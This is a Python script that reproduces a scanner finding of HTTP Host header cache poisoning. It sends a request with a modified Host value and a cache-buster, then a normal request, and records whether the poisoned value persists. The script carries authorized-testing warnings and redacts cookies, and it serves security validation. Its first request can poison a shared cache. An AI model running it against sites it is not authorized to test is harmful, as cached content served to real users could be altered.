#!/usr/bin/env python3
"""
WCVS-style HTTP Host header cache-poisoning validation.

Authorized testing only. This reproduces the request pattern shown in the
provided WCVS output:
  1) GET the same URL + cache-buster with modified Host
  2) GET the same URL + cache-buster with normal Host
  3) Compare the second response for the modified Host value

Install:
    py -m pip install requests

Example matching the supplied WCVS finding:
    py host_cache_check_wcvs.py ^
      --url "https://www.example.com/page?cb=1" ^
      --poison-host "www.example.com:31337" ^
      --cookie "ASP.NET_SessionId=YOUR_AUTHORIZED_TEST_SESSION"

If the endpoint does not require a session cookie, omit --cookie.
The script does not follow redirects and does not send Cache-Control: no-cache.
"""

import argparse
import json
import re
import secrets
import time
from datetime import datetime, timezone
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

import requests

CACHE_HEADER_NAMES = (
    "Age", "X-Cache", "X-Cache-Hits", "CF-Cache-Status",
    "Cache-Control", "Pragma", "Expires", "Vary", "Via",
    "ETag", "Last-Modified", "Location"
)

def add_query_parameter(url, name, value):
    parts = urlsplit(url)
    query = parse_qsl(parts.query, keep_blank_values=True)
    query = [(k, v) for k, v in query if k != name]
    query.append((name, value))
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(query), parts.fragment))

def safe_headers(headers):
    output = {}
    for key, value in headers.items():
        if key.lower() in ("set-cookie", "authorization", "proxy-authenticate"):
            output[key] = "[REDACTED]"
        else:
            output[key] = value
    return output

def send_request(url, host, cookie, user_agent, timeout, verify_tls, label):
    headers = {
        "Host": host,
        "User-Agent": user_agent,
        "Accept": "*/*",
        "Connection": "close",
    }
    if cookie:
        headers["Cookie"] = cookie

    started = datetime.now(timezone.utc).isoformat()
    try:
        # Separate TCP/TLS connection for each request, same supplied Cookie.
        response = requests.get(
            url,
            headers=headers,
            timeout=timeout,
            verify=verify_tls,
            allow_redirects=False,
        )
        body = response.content.decode(response.encoding or "utf-8", errors="replace")
        return {
            "label": label,
            "timestamp": started,
            "url": url,
            "sent_host": host,
            "status": response.status_code,
            "response_headers": safe_headers(response.headers),
            "cache_headers": {
                k: response.headers.get(k)
                for k in CACHE_HEADER_NAMES
                if response.headers.get(k) is not None
            },
            "body_length": len(response.content),
            "body": body,
            "error": None,
        }
    except requests.RequestException as exc:
        return {
            "label": label,
            "timestamp": started,
            "url": url,
            "sent_host": host,
            "error": str(exc),
        }

def occurrences(text, needle):
    if not text or not needle:
        return 0
    return text.count(needle)

def snippets(text, needle, limit=8, radius=100):
    found = []
    start = 0
    while len(found) < limit:
        index = text.find(needle, start)
        if index < 0:
            break
        left = max(0, index - radius)
        right = min(len(text), index + len(needle) + radius)
        found.append(text[left:right].replace("\r", " ").replace("\n", " "))
        start = index + len(needle)
    return found

def main():
    parser = argparse.ArgumentParser(
        description="WCVS-style two-request Host header cache-poisoning check."
    )
    parser.add_argument("--url", required=True, help="Exact affected URL from WCVS/Burp")
    parser.add_argument("--poison-host", required=True, help="Modified Host, e.g. www.example.com:31337")
    parser.add_argument("--cookie", default="", help="Cookie header value, e.g. ASP.NET_SessionId=...")
    parser.add_argument("--cachebuster-name", default="cbwcvs")
    parser.add_argument("--cachebuster-value", default="", help="Optional fixed value; otherwise generated")
    parser.add_argument("--user-agent", default="WebCacheVulnerabilityScanner v2.0.0")
    parser.add_argument("--timeout", type=float, default=20)
    parser.add_argument("--delay", type=float, default=1)
    parser.add_argument("--insecure", action="store_true", help="Disable TLS certificate verification")
    parser.add_argument("--output", default="host_cache_wcvs_evidence.json")
    args = parser.parse_args()

    parts = urlsplit(args.url)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        parser.error("--url must be a complete http:// or https:// URL")
    if not args.poison_host.strip() or re.search(r"[\r\n]", args.poison_host):
        parser.error("Invalid --poison-host")

    normal_host = parts.netloc
    cb_value = args.cachebuster_value or ("cb" + secrets.token_hex(7))
    test_url = add_query_parameter(args.url, args.cachebuster_name, cb_value)

    print("[*] Exact test URL       :", test_url)
    print("[*] Normal Host         :", normal_host)
    print("[*] Modified Host       :", args.poison_host)
    print("[*] Cookie supplied     :", "yes" if args.cookie else "no")
    print("[*] User-Agent          :", args.user_agent)
    print("[!] Use only an approved test endpoint. The first request may populate a shared cache.")

    evidence = {
        "tool": "WCVS-style Host Header Cache Validation",
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "original_url": args.url,
        "test_url_with_cachebuster": test_url,
        "cachebuster": {"name": args.cachebuster_name, "value": cb_value},
        "normal_host": normal_host,
        "modified_host": args.poison_host,
        "cookie_supplied": bool(args.cookie),
        "user_agent": args.user_agent,
        "stages": [],
    }

    print("\n[1/2] Modified Host request...")
    first = send_request(
        test_url, args.poison_host, args.cookie, args.user_agent,
        args.timeout, not args.insecure, "modified_host"
    )
    evidence["stages"].append(first)
    if first.get("error"):
        print("[!] Request failed:", first["error"])
    else:
        print("    Status:", first["status"])
        print("    Body length:", first["body_length"])
        print("    Poison value occurrences in first body:",
              occurrences(first["body"], args.poison_host))

    time.sleep(max(0, args.delay))

    print("\n[2/2] Normal Host verification request (same URL, cache-buster and cookie)...")
    second = send_request(
        test_url, normal_host, args.cookie, args.user_agent,
        args.timeout, not args.insecure, "normal_host_verification"
    )
    evidence["stages"].append(second)
    if second.get("error"):
        print("[!] Request failed:", second["error"])
    else:
        count = occurrences(second["body"], args.poison_host)
        print("    Status:", second["status"])
        print("    Body length:", second["body_length"])
        print("    Poison value occurrences in second body:", count)
        print("    Cache-related response headers:")
        for key, value in second["cache_headers"].items():
            print(f"      {key}: {value}")

        evidence["verification"] = {
            "poison_value_occurrences_in_second_body": count,
            "poison_value_snippets": snippets(second["body"], args.poison_host),
            "second_body_contains_poison_value": count > 0,
            "first_and_second_body_identical": (
                not first.get("error") and first.get("body") == second.get("body")
            ),
        }

        if count > 0:
            evidence["assessment"] = (
                "PERSISTENCE REPRODUCED: the response to the normal Host request "
                "contains the modified Host value. Confirm that this response was "
                "served by a shared cache and assess impact before final severity."
            )
        else:
            evidence["assessment"] = (
                "NOT REPRODUCED in this run: the normal-Host response did not contain "
                "the modified Host value. Check endpoint, cookie/session, cache-buster, "
                "Host value, and cache behavior against the original WCVS test."
            )

    with open(args.output, "w", encoding="utf-8") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)

    print("\n[*] Assessment:")
    print("    " + evidence.get("assessment", "INCONCLUSIVE"))
    print("[*] Evidence saved:", args.output)
    print("\nNote: persistence in the second response is strong evidence, but verify")
    print("shared-cache behavior. A reflected value in the first response alone")
    print("is not sufficient to establish cache poisoning.")

if __name__ == "__main__":
    main()
